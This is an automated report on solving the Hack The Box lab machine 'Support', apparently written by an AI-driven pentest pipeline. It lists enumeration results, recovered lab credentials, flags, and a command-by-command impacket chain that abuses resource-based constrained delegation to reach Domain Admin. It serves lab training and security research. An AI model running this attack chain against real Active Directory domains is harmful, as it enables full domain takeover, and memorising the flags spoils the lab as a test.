# Support (HTB machine 484)

- **Difficulty** 45 (Easy), Windows
- **Started** 2026-11-27T13:09:11Z, IP `10.129.230.181`
- **ArTeX task** 135
- **User flag** `af7548eed9eb50b0e349495d23e3d757` — accepted
- **Root flag** `d4249e9493a834e113cc9bd3bf8e0fc4` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 174 blobs referencing `10.129.230.181`.
- ArTeX task `135`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Anonymous SMB share support-tools leaks LDAP service credential in UserInfo.exe (finding #270, `credential-exposure`)
  - **critical** — Resource-Based Constrained Delegation via FullControl on DC$ yields Domain Administrator (RBCD chains to admin) (finding #271, `privilege-escalation`)
  - **medium** — Cleartext password stored in AD 'info' attribute of user support, readable by any authenticated LDAP user (finding #272, `credential-exposure`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.230.181 — DC DC.support.htb / support.htb, Windows Server 2022 Build 20348 (SMB server name DC), ports 139/445 open. (finding #270)
- Interface: SMB share \\10.129.230.181\support-tools (guest/anonymous read), plus LDAP on 389 as the downstream consumer of the leaked credential. (finding #270)
- File: support-tools\UserInfo.exe.zip → UserInfo.exe (12,288-byte PE32 .NET v4.8 assembly, UserInfo 1.0.0.0, PDB C:\Users\0xdf\source\repos\UserInfo\obj\Release\UserInfo.pdb). (finding #270)
- Secret: <redacted> = 0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E; key = armando; decoded = SUPPORT\ldap:nvEfEK16^1aM4$e7AclUf8x$<password omitted>. (finding #270)
- Asset: SUPPORT.HTB domain controller 10.129.230.181 (dc.support.htb, Windows Server 2022). (finding #271)
- Object: CN=DC,OU=Domain Controllers,DC=support,DC=htb (computer DC$, SID S-1-5-21-1677581083-3380853377-188903654-…). (finding #271)
- Primitive: inherit-able FullControl ACE for group CN=Shared Support Accounts,CN=Users,DC=support,DC=htb (SID …-1103); members include CN=support (SID …-1105). (finding #271)
- Attributes writable as a result: msDS-AllowedToActOnBehalfOfOtherIdentity, servicePrincipalName (proven), and any other attribute/ACL bit covered by 0xf01ff. (finding #271)
- Preconditions: any valid credential for a Shared Support Accounts member (here support:Ironside47pleasure40Watchful, exposed via the LDAP info attribute — see related finding #272) and a domain allowing machine-account creation (ms-DS-MachineAccountQuota, default 10 … (finding #271)
- Host: dc.support.htb / 10.129.230.181 (Windows DC, domain support.htb, NetBIOS SUPPORT). (finding #272)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #270 (high, `credential-exposure`) — Anonymous SMB share support-tools leaks LDAP service credential in UserInfo.exe**
- **Attack path:** The SMB share \\10.129.230.181\support-tools ("support staff tools") on the HTB Support domain controller is readable by an unauthenticated guest session, and it ships UserInfo.exe.zip, an internal .NET LDAP lookup tool that hardcodes the domain service account credential SUPPORT\ldap as a base64 blob obfuscated only by an XOR with the string armando and 0xdf. Decoding the blob yields a working password, giving an unauthenticated attacker authenticated LDAP access to the entire support.htb domain.
- **Reproduction / commands:** (1) Confirm SMB exposure: nmap -Pn -sT -p 139,445,389,5985 10.129.230.181 shows 445/tcp open (full service list for the box: 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985, 9389). (2) Log in anonymously and list shares with impacket using the guest account with an empty password (note: plain smbclient -U guest%guest fails with NT_STATUS_LOGON_FAILURE and a null smbclient session cannot tree-connect — NT_STATUS_ACCESS_DENIED — so use impacket's … (3) Enumerate and download the share contents: files = c.listPath('support-tools', '*') # 7 files, incl. UserInfo.exe.zip (277499 bytes) with open('UserInfo.exe.zip','wb') as f: c.getFile('support-tools', 'UserInfo.exe.zip', f.write) c.logoff() (4) Extract and locate the embedded secret: <redacted> -o UserInfo.exe.zip, then strings -e l -n 6 UserInfo.exe (UTF-16LE strings) which prints the enc_password blob and the key armando alongside LDAP://support.htb and support\ldap.

**Finding #271 (critical, `privilege-escalation`) — Resource-Based Constrained Delegation via FullControl on DC$ yields Domain Administrator (RBCD chains to admin)**
- **Attack path:** The domain group Shared Support Accounts (of which the low-privileged user support is a member) holds an inheritable FullControl (0xf01ff) ACE on the domain controller's own computer object CN=DC,OU=Domain Controllers,DC=support,DC=htb (DC$). Because that ACE allows the group to rewrite the object's sensitive attributes, support could (1) create a machine account, (2) set msDS-AllowedToActOnBehalfOfOtherIdentity on DC$ to point at it, and (3) perform an S4U2self/S4U2Proxy exchange that minted a cifs/dc.support.htb service ticket as Administrator — yielding full domain compromise and both flags.
- **Reproduction / commands:** (1) Confirm the excessive ACE on the DC computer object dacledit.py -action read -target 'DC$' -dc-ip 10.129.230.181 \ 'support.htb/support:Ironside47pleasure40Watchful' 2>&1 | grep -B3 -A4 -i "support" Expected: Access mask : FullControl (0xf01ff) / Trustee (SID) : Shared … (2) Create an attacker-controlled machine account (satisfies the "delegate-from" side of RBCD) addcomputer.py -computer-name 'FAKE$' -computer-pass '<password omitted>!' \ 'support.htb/support:Ironside47pleasure40Watchful' (3) Write the RBCD attribute on DC$ — this is the escalation itself, permitted only by the FullControl ACE rbcd.py -delegate-from 'FAKE$' -delegate-to 'DC$' -action write \ Expected: [*] Delegation rights modified successfully! / [*] FAKE$ can now impersonate users on DC$ … (4) Obtain a service ticket as Administrator via S4U2self + S4U2Proxy unset KRB5CCNAME getST.py -spn cifs/dc.support.htb -impersonate Administrator \ Expected: [*] Requesting S4U2self / [*] Requesting S4U2Proxy / [*] Saving ticket in …

**Finding #272 (medium, `credential-exposure`) — Cleartext password stored in AD 'info' attribute of user support, readable by any authenticated LDAP user**
- **Attack path:** The Active Directory account CN=support,CN=Users,DC=support,DC=htb on the domain controller dc.support.htb (10.129.230.181) stores its account password in cleartext in the standard, world-readable LDAP info attribute (Ironside47pleasure40Watchful). Any principal that can bind to LDAP — in this engagement the low-privileged service account SUPPORT\ldap — can retrieve it with a single generic (objectClass=user) search, converting an LDAP-only credential into a valid interactive domain credential for the support user.
- **Reproduction / commands:** (1) Obtain any LDAP-capable domain credential (here SUPPORT\ldap, itself recovered from the support-tools share — finding #270). (2) Bind to LDAP on the DC and enumerate all user objects requesting all attributes. (3) Observe the info attribute of CN=support containing the cleartext password. (4) Validate the credential by authenticating to SMB as support and listing shares.

### Privilege escalation

- **Finding #271 (critical) — Resource-Based Constrained Delegation via FullControl on DC$ yields Domain Administrator (RBCD chains to admin):** The domain group Shared Support Accounts (of which the low-privileged user support is a member) holds an inheritable FullControl (0xf01ff) ACE on the domain controller's own computer object CN=DC,OU=Domain Controllers,DC=support,DC=htb (DC$). Because that ACE allows the group to rewrite the object's sensitive attributes, support could (1) create a machine account, (2) set msDS-AllowedToActOnBehalfOfOtherIdentity on DC$ to point at it, and (3) perform an S4U2self/S4U2Proxy …
- **Finding #272 (medium) — Cleartext password stored in AD 'info' attribute of user support, readable by any authenticated LDAP user:** The Active Directory account CN=support,CN=Users,DC=support,DC=htb on the domain controller dc.support.htb (10.129.230.181) stores its account password in cleartext in the standard, world-readable LDAP info attribute (Ironside47pleasure40Watchful). Any principal that can bind to LDAP — in this engagement the low-privileged service account SUPPORT\ldap — can retrieve it with a single generic (objectClass=user) search, converting an LDAP-only credential into a valid …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 484).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=135` has status `done`, completed `2026-11-27T13:19:50.191673+00:00`.
- Findings recorded for this task: 3 (finding IDs #270, #271, #272).
- Measured impact recorded in finding reports: #270: 1 of 6 shares (support-tools) was readable anonymously and yielded 7 files (2.8 MB–48 MB tooling plus UserInfo.exe.zip, 277,499 bytes) — 100% of the intended content of that share was downloadable without credentials. 1 credential was recovered from the binary and verified live … | #271: ACL exposure: 1 of the ACEs enumerated on DC$ (ACE[15], of at least 46 in the DACL) grants Access mask: FullControl (0xf01ff) to Shared Support Accounts (S-1-5-21-1677581083-3380853377-188903654-1103) with CONTAINER_INHERIT_ACE. Privilege chain executed end-to-end (5/5 steps …

### Source references

- Queue entry: `notes/queue.json` (id 484, slug `support-484`, state `solved`, retired `true`).
- Task record: `data/tasks/135/` (24 files; task name `HTB Support (10.129.230.181)`).
- Local ARTEX task DB findings: #270, #271, #272.
- Captured transcripts: `data/transcripts/conv-271.jsonl`, `data/transcripts/conv-272.jsonl`, `data/transcripts/conv-273.jsonl`, `data/transcripts/exp135-planner.jsonl`, `data/transcripts/exp135-worker-i1731.jsonl`, `data/transcripts/exp135-worker-i1738.jsonl`, `data/transcripts/exp135-worker-i1740.jsonl`, `data/transcripts/exp135-worker-i1742.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 174 blobs referencing `10.129.230.181`.
- Historical ARTEX run log: `.work/logs/box-484.log` (main checkout).
